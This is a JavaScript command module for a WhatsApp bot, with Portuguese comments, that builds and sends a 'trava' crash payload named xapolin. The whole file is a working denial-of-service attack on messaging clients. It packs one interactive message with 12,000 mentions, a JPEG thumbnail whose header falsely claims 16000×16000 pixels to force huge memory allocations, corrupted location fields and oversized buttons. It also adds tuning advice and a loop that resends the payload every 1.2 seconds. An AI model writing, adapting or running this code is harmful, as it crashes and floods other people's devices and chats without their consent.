import crypto from "node:crypto";
import { BOT_NAME, PREFIX } from "../../../config.js";
import {
  bombaVariada,
  executarTrava,
  jids,
  novoId,
  sleep,
  thumbPodre,
} from "../../../utils/travaLib.js";

/* ══════════════════════════════════════════════════════════════════════
   XAPOLIN — UM ENVIO. TUDO DENTRO. (ajustes só no CONFIG)
   ──────────────────────────────────────────────────────────────────────
   O payload é um interactiveMessage com:

   header.locationMessage .... cartão de mapa de verdade (não é texto),
                               com os campos todos corrompidos:
                                 name ......... `charsNome` acentos
                                 address ...... `charsEndereco` + `quebrasEndereco` parágrafos vazios
                                 comment ...... `charsComentario` acentos
                                 latitude/longitude ... 912° e 1812° (fora de faixa)
                                 accuracyInMeters ..... 99999
                                 url .................. maps com 400 dígitos
                                 isLive ............... true, sem transmissão
                               Cada um desses campos é medido antes do cartão existir.

   contextInfo.mentionedJid .. `mencoes` JIDs. É o vetor de RAM: cada um
                               vira resolução de contato, destaque e chip.
                               12.000 no padrão. Acima de ~15.000 o Android
                               trunca a lista e perde menções.

   contextInfo.jpegThumbnail . JPEG de ~300 bytes com SOF mentindo
                               `thumbLado`×`thumbLado`. O cliente dimensiona
                               bitmap pelo SOF. O mesmo thumb vai de novo
                               dentro da localização e dentro da citação:
                               três alocações por mensagem.

   contextInfo.quotedMessage . citação falsa com stanzaId inventado. O app
                               renderiza bolha de citação, thumb e legenda
                               antes de qualquer outra coisa.

   nativeFlowMessage ......... 3 controles + 2 single_select de
                               `selectSecoes`×`selectLinhas` linhas +
                               cta_copy/cta_url/cta_call/send_location +
                               `quickExtra` respostas rápidas de
                               `charsBotao` caracteres. Cada tipo de botão
                               usa um construtor diferente no app.

   body ...................... `charsCorpo` acentos + `quebrasCorpo`
                               parágrafos + `tokensNoCorpo` menções clicáveis.

   viewOnceMessageV2 ......... desembrulho duplo antes de renderizar.

   messageSecret ............. 32 bytes. Sem isso o fluxo nativo responde torto.

   `reagir: true` liga o listener dos botões. A trava continua sendo UM
   envio; só manda mais se alguém apertar LOOP ou RAJADA.

   ONDE SUBIR: mencoes → thumbLado → charsEndereco → selectSecoes → quickExtra
   SE REJEITAR: quickExtra → selectSecoes → charsBotao → mencoes → thumbLado
   ══════════════════════════════════════════════════════════════════════ */

const CONFIG = {
  mencoes: 12000,
  tokensNoCorpo: 1800,
  charsCorpo: 8000,
  quebrasCorpo: 400,
  charsNome: 8000,
  charsEndereco: 12000,
  quebrasEndereco: 600,
  charsComentario: 12000,
  charsRodape: 2000,
  charsBotao: 4000,
  quickExtra: 12,
  selectSecoes: 10,
  selectLinhas: 10,
  selectDesc: 200,
  thumbLado: 16000,
  viewOnce: true,
  reagir: true,
  rajadas: 3,
  pausa: 200,
};

const RODAPE = "⛧ xapolin ── o grupo é dele";
const hash = () => crypto.randomBytes(32);
const thumbMentirosa = () => thumbPodre(CONFIG.thumbLado);

const botao = (name, params) => ({
  name,
  buttonParamsJson: JSON.stringify(params),
});

const quick = (id, texto) =>
  botao("quick_reply", { display_text: texto, id });

const selects = () =>
  [0, 1].map((n) =>
    botao("single_select", {
      title: `⛧ SETOR ${n + 1}`,
      sections: Array.from({ length: CONFIG.selectSecoes }, (_, s) => ({
        title: `⛧ ${bombaVariada(120)}`,
        rows: Array.from({ length: CONFIG.selectLinhas }, (_, r) => ({
          id: `xapolin_s${n}_${s}_${r}`,
          title: `☠ item ${r + 1}`,
          description: bombaVariada(CONFIG.selectDesc),
        })),
      })),
    }),
  );

const botoes = () => [
  quick("xapolin_loop", "⛧ LOOP"),
  quick("xapolin_mais", "🩸 RAJADA"),
  quick("xapolin_parar", "☠ PARAR"),
  ...selects(),
  botao("cta_copy", {
    display_text: "⛧ COPIAR",
    copy_code: "9".repeat(2000),
  }),
  botao("cta_url", {
    display_text: "🩸 ABRIR",
    url: "https://maps.google.com/?q=" + "9".repeat(1500),
  }),
  botao("cta_call", {
    display_text: "☠ LIGAR",
    phone_number: "5511999999999",
  }),
  botao("send_location", { display_text: "⛧ ENVIAR LOCAL" }),
  ...Array.from({ length: CONFIG.quickExtra }, (_, i) =>
    quick(`xapolin_x${i}`, "x".repeat(CONFIG.charsBotao)),
  ),
];

/* ── PAYLOAD ÚNICO ─────────────────────────────────────────────────────
   Uma função, uma mensagem, todos os vetores juntos. */
function nuke(sock, jid) {
  const lista = jids(CONFIG.mencoes);
  const tokens = lista
    .slice(0, CONFIG.tokensNoCorpo)
    .map((j) => "@" + j.split("@")[0])
    .join(" ");

  const interactive = {
    contextInfo: {
      mentionedJid: lista,
      jpegThumbnail: thumbMentirosa(),
      forwardingScore: 999,
      isForwarded: true,
      expiration: 0,
      remoteJid: jid,
      stanzaId: novoId(),
      participant: sock.user?.id,
      quotedMessage: {
        imageMessage: {
          url: "",
          mimetype: "image/jpeg",
          caption: bombaVariada(4000),
          fileSha256: hash(),
          fileLength: 0,
          height: CONFIG.thumbLado,
          width: CONFIG.thumbLado,
          mediaKey: hash(),
          fileEncSha256: hash(),
          directPath: "",
          mediaKeyTimestamp: 0,
          jpegThumbnail: thumbMentirosa(),
        },
      },
      deviceListMetadata: {
        senderKeyHash: hash(),
        senderTimestamp: Date.now(),
        senderAccountType: 0,
        receiverAccountType: 0,
        recipientKeyHash: hash(),
        recipientTimestamp: Date.now(),
      },
      deviceListMetadataVersion: 2,
    },
    header: {
      title: `⛧ ${BOT_NAME} — XAPOLIN`,
      subtitle: "aparelho localizado · não desligue",
      hasMediaAttachment: true,
      locationMessage: {
        degreesLatitude: 912.345678,
        degreesLongitude: 1812.345678,
        name: `⛧ ${bombaVariada(CONFIG.charsNome)}`,
        address: `${bombaVariada(CONFIG.charsEndereco)}\n${"\n".repeat(
          CONFIG.quebrasEndereco,
        )}`,
        url: "https://maps.google.com/?q=" + "9".repeat(400),
        isLive: true,
        accuracyInMeters: 99999,
        speedInMps: 999,
        degrees: 999,
        comment: bombaVariada(CONFIG.charsComentario),
        jpegThumbnail: thumbMentirosa(),
      },
    },
    body: {
      text: `${bombaVariada(CONFIG.charsCorpo)}\n${"\n".repeat(
        CONFIG.quebrasCorpo,
      )}\n\n${tokens}`,
    },
    footer: { text: `⛧ ${bombaVariada(CONFIG.charsRodape)}` },
    nativeFlowMessage: {
      messageVersion: 1,
      messageParamsJson: "{}",
      buttons: botoes(),
    },
  };

  return {
    messageContextInfo: {
      deviceListMetadata: {
        senderKeyHash: hash(),
        senderTimestamp: Date.now(),
        senderAccountType: 0,
        receiverAccountType: 0,
        recipientKeyHash: hash(),
        recipientTimestamp: Date.now(),
      },
      deviceListMetadataVersion: 2,
      messageSecret: crypto.randomBytes(32),
    },
    ...(CONFIG.viewOnce
      ? { viewOnceMessageV2: { message: { interactiveMessage: interactive } } }
      : { interactiveMessage: interactive }),
  };
}

/* ── BOTÕES (opcional, só se alguém apertar) ───────────────────────────
   O listener trata buttonsResponseMessage e interactiveResponseMessage.
   Ids sem prefixo de propósito: o despachante não trata como comando. */
function idDoBotao(m) {
  let msg = m.message || {};
  if (msg.ephemeralMessage?.message) msg = msg.ephemeralMessage.message;
  if (msg.viewOnceMessageV2?.message) msg = msg.viewOnceMessageV2.message;

  const direto =
    msg.buttonsResponseMessage?.selectedButtonId ||
    msg.templateButtonReplyMessage?.selectedId;
  if (direto) return direto;

  const json =
    msg.interactiveResponseMessage?.nativeFlowResponseMessage?.paramsJson;
  if (!json) return null;

  try {
    return JSON.parse(json).id || null;
  } catch {
    return null;
  }
}

const loops = new Map();

function pararLoop(jid) {
  const timer = loops.get(jid);
  if (timer) clearInterval(timer);
  loops.delete(jid);
}

function garantirListener(sock) {
  if (!CONFIG.reagir || sock.__xapolinListener) return;
  sock.__xapolinListener = true;

  sock.ev.on("messages.upsert", async ({ messages }) => {
    for (const m of messages || []) {
      const id = idDoBotao(m);
      if (!id || !id.startsWith("xapolin_")) continue;

      const jid = m.key?.remoteJid;
      if (!jid) continue;

      try {
        if (id === "xapolin_parar") {
          pararLoop(jid);
          continue;
        }

        if (id === "xapolin_loop") {
          if (loops.has(jid)) continue;
          loops.set(
            jid,
            setInterval(() => {
              sock
                .relayMessage(jid, nuke(sock, jid), { messageId: novoId() })
                .catch(() => {});
            }, 1200),
          );
        }

        await sock.relayMessage(jid, nuke(sock, jid), { messageId: novoId() });
      } catch (e) {
        console.error("[trava:xapolin:botao]", e.message);
      }
    }
  });
}

const mod = {
  slug: "xapolin",
  nome: "xapolin",
  async run(sock, jid) {
    garantirListener(sock);
    pararLoop(jid);

    for (let i = 1; i <= Math.max(1, CONFIG.rajadas); i++) {
      try {
        await sock.relayMessage(jid, nuke(sock, jid), { messageId: novoId() });
      } catch (e) {
        console.error("[trava:xapolin:envio]", e.message);
      }
      if (i < CONFIG.rajadas) await sleep(CONFIG.pausa);
    }
  },
};

export default {
  name: "xapolin",
  description:
    "Um payload: localização corrompida com botões presos, citação falsa, thumbnail mentirosa e menções em massa.",
  commands: ["xapolin", "trava-xapolin"],
  usage: `${PREFIX}xapolin`,

  handle: (ctx) => executarTrava(ctx, mod),
};